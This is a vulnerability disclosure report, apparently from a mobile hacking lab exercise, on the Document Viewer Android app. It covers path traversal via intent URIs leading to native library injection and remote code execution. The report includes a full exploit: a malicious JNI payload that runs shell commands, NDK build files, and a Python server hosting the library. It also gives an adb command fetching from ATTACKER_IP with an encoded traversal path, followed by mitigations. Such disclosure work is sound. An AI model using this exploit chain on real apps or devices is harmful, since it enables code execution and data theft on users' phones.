Vulnerability Details
TESTER NAME: YASH KARALKAR

Date of Discovery: 21/03/2026

Report Date: 21/03/2026

Vendor/Product: MobileHackingLab Document Viewer Application

Package Name: com.mobilehackinglab.documentviewer

Severity: Critical

CVSS Score: 9.8 (Critical)

Vulnerability Details

a.	Vulnerability Type :- 
1.	Remote Code Execution (RCE)
2.	Path Traversal
3.	Insecure Intent Handling
4.	Dynamic Library Loading from Untrusted Locations

b.	Affected Component
1.	MainActivity - Intent handling mechanism
2.	CopyUtil - File copy functionality
3.	Native library loading system (loadProLibrary method)

Attack Vector
Remote - via specially crafted HTTP URLs with path traversal sequences 
Vulnerability Disclosure Report
A. Summary
A critical security vulnerability has been discovered in the MobileHackingLab Document Viewer Android application that allows remote attackers to achieve arbitrary code execution on affected devices. The vulnerability combines an insecure intent handling mechanism with dynamic library loading from user-writable locations, enabling attackers to place and execute malicious native libraries through path traversal techniques.
B. Tools Used
1.	Jadx
2.	Memu Emulator
3.	Android NDK
4.	ADB
5.	Python HTTP Server
C. Technical Description
1. Intent Filter Analysis
The application exposes an overly permissive intent filter in its manifest:
xml
<intent-filter>
    <action android:name="android.intent.action.VIEW"/>
    <category android:name="android.intent.category.DEFAULT"/>
    <category android:name="android.intent.category.BROWSABLE"/>
    <data android:scheme="file"/>
    <data android:scheme="http"/>
    <data android:scheme="https"/>
    <data android:mimeType="application/pdf"/>
</intent-filter>

This configuration allows the application to handle VIEW intents with HTTP/HTTPS schemes and PDF MIME types, making it externally accessible.




2. Vulnerable Code Path
When the application receives a VIEW intent, the handleIntent() method processes the URI:
java
private final void handleIntent() {
    Intent intent = getIntent();
    String action = intent.getAction();
    Uri data = intent.getData();
    if (Intrinsics.areEqual("android.intent.action.VIEW", action) && data != null) {
        CopyUtil.INSTANCE.copyFileFromUri(data).observe(this, ...); }}
3. Path Traversal Vulnerability
The copyFileFromUri method creates a file path using the URI's last path segment without proper sanitization:
java
String lastPathSegment = uri.getLastPathSegment();
if (lastPathSegment == null) {
    lastPathSegment = "download.pdf";
}
File outFile = new File(file, lastPathSegment);

This allows directory traversal using ..%2F encoded sequences.
4. Insecure Native Library Loading
The application attempts to load a "pro version" native library from application files directory:
java
File libraryFolder = new File(getApplicationContext().getFilesDir(), "native-libraries/" + abi);
File libraryFile = new File(libraryFolder, "libdocviewer_pro.so");
System.load(libraryFile.getAbsolutePath());

The library is loaded from a path that can be written to by the application, making it susceptible to library injection.
________________________________________






D.	Proof of Concept
Exploitation Steps
1. Create Malicious Native Library
Create payload.c with code execution payload:
Payload.c
#include <jni.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>

JNIEXPORT void JNICALL
Java_com_mobilehackinglab_documentviewer_MainActivity_initProFeatures(JNIEnv *env, jobject thiz) {
    // Execute multiple commands to demonstrate RCE
    const char *commands[] = {
        "id > /data/data/com.mobilehackinglab.documentviewer/pwned_id.txt",
        "whoami > /data/data/com.mobilehackinglab.documentviewer/pwned_user.txt",
        "ps -A | grep documentviewer > /data/data/com.mobilehackinglab.documentviewer/pwned_process.txt",
        "getprop ro.product.cpu.abi > /data/data/com.mobilehackinglab.documentviewer/pwned_arch.txt",
        "echo 'RCE Successful!' > /data/data/com.mobilehackinglab.documentviewer/pwned_flag.txt",
        NULL
    };
    
    for (int i = 0; commands[i] != NULL; i++) {
        system(commands[i]);
    }
}

2. Compile Library for Target Architecture
Using Android NDK (r27d) with the following build configuration:
Android.mk:
LOCAL_PATH := $(call my-dir)

include $(CLEAR_VARS)
LOCAL_MODULE    := docviewer_pro
LOCAL_SRC_FILES := payload.c
LOCAL_LDLIBS    := -llog

include $(BUILD_SHARED_LIBRARY)
Application.mk:
APP_ABI := armeabi-v7a arm64-v8a x86 x86_64
APP_PLATFORM := android-21
APP_STL := c++_static
Build command:
text
ndk-build.cmd

3. Host Malicious Library
Python
from http.server import HTTPServer, BaseHTTPRequestHandler
import os

class SOHandler(BaseHTTPRequestHandler):
    def do_GET(self):
        so_path = r"C:\path\to\compiled\libs\x86_64\libdocviewer_pro.so"
        
        if os.path.exists(so_path):
            with open(so_path, 'rb') as f:
                self.send_response(200)
                self.send_header('Content-Type', 'application/octet-stream')
                self.end_headers()
                self.wfile.write(f.read())
            print(f"Served: {self.path}")

HTTPServer(('', 1234), SOHandler).serve_forever()
 
4. Exploit Path Traversal
Execute the crafted intent to download malicious library to the application's native library directory:
CMD Commands
> adb shell am start -a android.intent.action.VIEW  -n com.mobilehackinglab.documentviewer/.MainActivity  -d "http://ATTACKER_IP:1234/..%2F..%2F..%2F..%2F..%2F..%2F..%2F..%2F..%2F..%2F..%2F..%2F..%2F..%2F..%2F..%2F..%2F..%2F..%2F..%2F..%2Fdata%2Fdata%2Fcom.mobilehackinglab.documentviewer%2Ffiles%2Fnative-libraries%2Fx86_64%2Flibdocviewer_pro.so"
 

5. Trigger Library Loading
1.	Close the application from launcher
2.	Reopen the application
3.	Load any PDF file to trigger the library loading mechanism

6. Verify Remote Code Execution
CMD Commands
adb shell cat /data/data/com.mobilehackinglab.documentviewer/pwned_flag.txt
output: RCE Successful!

   
   
Impact Assessment
a.	Severity: Critical
1.	Confidentiality Impact: Complete - Attacker can read any file accessible to the application
2.	Integrity Impact: Complete - Attacker can modify application data and behavior
3.	Availability Impact: Complete - Attacker can crash the application or device
4.	Privilege Escalation: Application-level privileges with potential for further escalation

b.	Potential Consequences
1.	Data Theft: Access to application data, user documents, and shared preferences
2.	Device Compromise: Potential pivot to other applications or system services
3.	Persistence: Malicious library remains installed and executes on application start
4.	Lateral Movement: Access to other applications' data through shared storage

c.	Root Cause Analysis
1.	Missing Input Validation: The application fails to validate or sanitize URI path segments
2.	Path Traversal Vulnerability: No protection against “..%2F” encoded directory traversal
3.	Insecure Library Loading: Loading native libraries from user-writable locations
4.	Overly Permissible Intent Filter: Exposing the application to external intents without proper validation 
5.	Lack of Signature Verification: No integrity checks for loaded native libraries

Recommended Fixes
Mitigation
1.	Input Validation: Implement strict validation for all URI path segments
2.	Path Traversal Prevention: Remove or sanitize “..” and “..%2F” sequences
3.	Bundle Native Libraries: Package pro version libraries within the APK instead of downloading
4.	Signature Verification: Implement cryptographic verification for dynamically loaded libraries
5.	Intent Validation: Validate intent sources and restrict to trusted schemes only
6.	Principle of Least Privilege: Minimize file system access and external intent handling
7.	Use Content Providers: Implement secure file sharing through Content Providers
